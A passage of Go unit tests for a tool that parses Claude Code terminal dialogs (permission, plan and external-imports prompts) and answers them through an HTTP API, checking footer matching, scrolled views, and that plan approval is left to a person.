		if p := readClaudeScreen(s).prompt; p != nil {
			t.Errorf("%s = %+v", name, p)
		}
	}
	rule := strings.Repeat("─", 100)
	if sc := readClaudeScreen(screen + "\n" + rule + "\n❯ \n" + rule + "\n  status"); sc.prompt != nil || sc.input != inputEmpty {
		t.Errorf("above an input box = %+v", sc)
	}
	// What the plan says is no option, nor its end.
	said := edit("   Steps", "   Would you like to proceed?\n\n   ❯ 1. Yes, delete all\n\n   ───────────────\n   ╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌\n   Steps")
	if p := readClaudeScreen(said).prompt; p == nil || labels(p) != all || !strings.Contains(p.Body, "1. Yes, delete all") {
		t.Errorf("options inside the plan = %+v", p)
	}
	whole := strings.Join(plainRows(t, "2.1.351-plan-fullscreen-titled"), "\n")
	last := strings.LastIndex(whole, dash)
	if p := readClaudeScreen(whole[:last] + whole[last+len(dash):]).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("no closing rule and no arrow = %+v", p)
	}
}

// Rows Claude Code 2.1.351 adds around a dialog are only taken in their place.
func TestClaude2_1_351RowLookalikes(t *testing.T) {
	join := func(name string) string { return strings.Join(plainRows(t, name), "\n") }
	// Blank rows over the session's title: a question with tabs alone.
	perm := plainRows(t, "2.1.351-permission-write-titled")
	n := len(perm) - 1
	if p := readClaudeScreen(strings.Join(perm[:n], "\n") + "\n\n\n" + perm[n]).prompt; p != nil {
		t.Errorf("a padded permission = %+v", p)
	}
	ask := join("2.1.351-ask-wizard-titled-submit")
	if p := readClaudeScreen(strings.Replace(ask, "  Ask  Size ✔   Extras ✔   Submit", "  Sizes", 1)).prompt; p != nil {
		t.Errorf("padded without tabs = %+v", p)
	}
	if p := readClaudeScreen(strings.Replace(ask, " lab-title ─", "─ lab-title ─", 1)).prompt; p != nil {
		t.Errorf("padded over a wider title = %+v", p)
	}
	// The count of hidden rows: only right over the footer, in its exact words.
	short := join("2.1.351-permission-bash-short")
	for _, row := range []string{" ↑ some more lines", "  ↑ 4 more lines", " ↑ 4 more lines of output"} {
		if p := readClaudeScreen(strings.Replace(short, " ↑ 4 more lines", row, 1)).prompt; p == nil || !strings.Contains(p.Options[3].Detail, "more lines") {
			t.Errorf("%q left out: %+v", row, p)
		}
	}
	// With the dialog's edge in view nothing should be hidden: not answered.
	whole := join("2.1.351-permission-bash")
	if p := readClaudeScreen(strings.Replace(whole, "\n\n tab to amend", "\n ↑ 4 more lines\n tab to amend", 1)).prompt; p == nil || p.Kind != "unsupported" || p.Title != "Bash command" || p.Options != nil {
		t.Errorf("hidden rows under an edge = %+v", p)
	}
	// Scrolled away: Claude Code draws it on a background, on the last row.
	away := fixtureText(t, "2.1.351-permission-bash-scrolled-away")
	if p := readClaudeScreen(join("2.1.351-permission-bash-scrolled-away")).prompt; p != nil {
		t.Errorf("the words in plain text = %+v", p)
	}
	if p := readClaudeScreen(away + "\n● later").prompt; p != nil {
		t.Errorf("output below it = %+v", p)
	}
	// The fullscreen pane: any dialog in it is read only.
	framed := strings.Replace(whole, strings.Repeat("─", 100), strings.Repeat("▔", 100), 1)
	if p := readClaudeScreen(framed).prompt; p == nil || p.Kind != "unsupported" || p.Options != nil || !p.textTitle {
		t.Errorf("a permission in the pane = %+v", p)
	}
	// Footers: the editor's hint, and a wrap before the last one.
	for footer, want := range map[string]bool{
		"enter to submit · ctrl+g to edit in VS Code · esc to cancel":       true,
		"enter to submit · ctrl+g to edit in nvim · esc to cancel":          true,
		"enter to submit · ctrl+g to edit in VS Code":                       false,
		"Run ctrl+g to edit in VS Code · esc to cancel":                     false,
		"ctrl+g to edit in the file, then save: it is done · esc to cancel": false,
	} {
		if isDialogFooter(footer) != want {
			t.Errorf("footer %q = %v", footer, !want)
		}
	}
	for _, tc := range []struct {
		prev, last string
		want       bool
	}{
		{"s to use this session only · enter to save", "· esc to cancel", true},
		{"enter to submit · ctrl+g to edit in VS", "Code · esc to cancel", true},
		{"Some text", "· esc to cancel", false},
		{"enter to select · esc to cancel", "· esc to cancel", false},
		{"Press it", "now · esc to cancel", false},
	} {
		if wrappedFooter(tc.prev, tc.last) != tc.want {
			t.Errorf("wrapped %q / %q = %v", tc.prev, tc.last, !tc.want)
		}
	}
}

// A plan in the fullscreen pane is answered as one in the classic renderer: by
// a person alone, and not once it was scrolled to another part.
func TestFullscreenPlanAnswers(t *testing.T) {
	shortConfirm(t)
	for _, name := range []string{"2.1.351-plan-fullscreen-middle", "2.1.351-plan-classic-tall"} {
		p := *readScreen(t, name).prompt
		for choice, want := range map[string]bool{"1": false, "2": false, "3": false, `"cancel"`: true} {
			if got := cliMayChoose(p, json.RawMessage(choice)); got != want {
				t.Errorf("%s: CLI may choose %s = %v", name, choice, got)
			}
		}
	}
	open := func(name string) (*fakeWriter, http.Handler, any) {
		t.Helper()
		f := newFakeWriter()
		f.session.Status = "blocked"
		f.screen = fixtureText(t, name)
		f.onKeys = func(f *fakeWriter, _ []string) { f.setScreen(boxScreen("")) }
		mux := agentMux(f)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/api/mux/panes/0/agent/prompt", nil))
		var out struct{ Prompt map[string]any }
		if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil || out.Prompt["promptId"] == nil {
			t.Fatalf("prompt = %d %s", rec.Code, rec.Body)
		}
		return f, mux, out.Prompt["promptId"]
	}
	f, mux, id := open("2.1.351-plan-fullscreen-start")
	f.setScreen(fixtureText(t, "2.1.351-plan-fullscreen-middle"))
	if code, _ := postJSON(t, mux, "/api/mux/panes/0/agent/answer", map[string]any{"promptId": id, "choice": 2}); code != http.StatusConflict || len(f.keys) != 0 {
		t.Errorf("a card read before scrolling = %d, keys %v", code, f.keys)
	}
	for choice, key := range map[any]string{2: "2", "cancel": "Escape"} {
		f, mux, id := open("2.1.351-plan-fullscreen-middle")
		if code, out := postJSON(t, mux, "/api/mux/panes/0/agent/answer", map[string]any{"promptId": id, "choice": choice}); code != http.StatusNoContent {
			t.Fatalf("choice %v = %d %v", choice, code, out)
		}
		if len(f.keys) != 1 || len(f.keys[0]) != 1 || f.keys[0][0] != key {
			t.Errorf("choice %v: keys = %v", choice, f.keys)
		}
	}
}

// Claude Code 2.1.353: a file to create taller than the pane, its footer a
// hint of two modified keys pressed twice, and "↑ 97 more lines" between the
// options and the footer.
func TestReadClaudeScreenScrolledCreateDialog(t *testing.T) {
	sc := readScreen(t, "2.1.353-permission-create-scrolled")
	p := sc.prompt
	if p == nil {
		t.Fatal("no dialog")
	}
	var opts []string
	for _, o := range p.Options {
		opts = append(opts, strconv.Itoa(o.Index)+". "+o.Label+o.Detail)
	}
	if p.Kind != "permission" || p.Title != "Do you want to create review-notes.md?" || strings.Join(opts, " | ") != "1. Yes | 2. No" {
		t.Errorf("prompt = %s %q %v", p.Kind, p.Title, opts)
	}
	// The card says its start is cut with a "…" row (findCutDialog).
	if !strings.HasPrefix(p.Body, "…") || !strings.Contains(p.Body, "Should the default change?") {
		t.Errorf("body = %q", p.Body)
	}
}

func TestIsLowerFooterHints(t *testing.T) {
	for footer, want := range map[string]bool{
		"tab to amend · ctrl+x ctrl+k twice to stop background agents · esc to cancel": true,
		"tab to amend · ctrl+x r to report unwanted prompt · esc to cancel":            true,
		"enter to confirm · esc to cancel":                                             true,
		"ctrl+x ctrl+k thrice to stop background agents · esc to cancel":               false,
		"see the docs for more to read · esc to cancel":                                false,
		"tab to amend · ctrl+x ctrl+k twice to stop background agents":                 false,
	} {
		if got := isLowerFooter(footer); got != want {
			t.Errorf("isLowerFooter(%q) = %v, want %v", footer, got, want)
		}
	}
}

// The external imports dialog is only taken whole: its own footer last, its two
// options under the pointer, its title under the top edge.
func TestClaudeImportsDialogOnlyWhole(t *testing.T) {
	screen := fixtureText(t, "2.1.358-external-imports")
	sc := readClaudeScreen(screen)
	if sc.prompt == nil || sc.prompt.Kind != "unsupported" || len(sc.prompt.Options) != 0 || sc.sig == "" {
		t.Fatalf("imports dialog = %+v", sc.prompt)
	}
	for name, edit := range map[string][2]string{
		"another footer":  {"esc to disable", "esc to quit"},
		"another title":   {"Allow external CLAUDE.md file imports?", "Allow something else?"},
		"another option":  {"Yes, allow external imports", "Yes, allow all imports"},
		"no pointer":      {"❯ No, disable", "  No, disable"},
		"options swapped": {"No, disable external imports", "Yes, allow external imports X"},
	} {
		changed := strings.Replace(screen, edit[0], edit[1], 1)
		if changed == screen {
			t.Fatalf("%s: edit did not apply", name)
		}
		if p := readClaudeScreen(changed).prompt; p != nil && p.Title == claudeImportsTitle {
			t.Errorf("%s: read as the imports dialog: %+v", name, p)
		}
	}
	// Under a starting agent it is a read-only card: nothing to answer.
	if p := startingReadOnly(sc.prompt); p.PromptID != "" || len(p.Options) != 0 || p.Title != claudeImportsTitle {
		t.Errorf("starting card = %+v", p)
	}
}
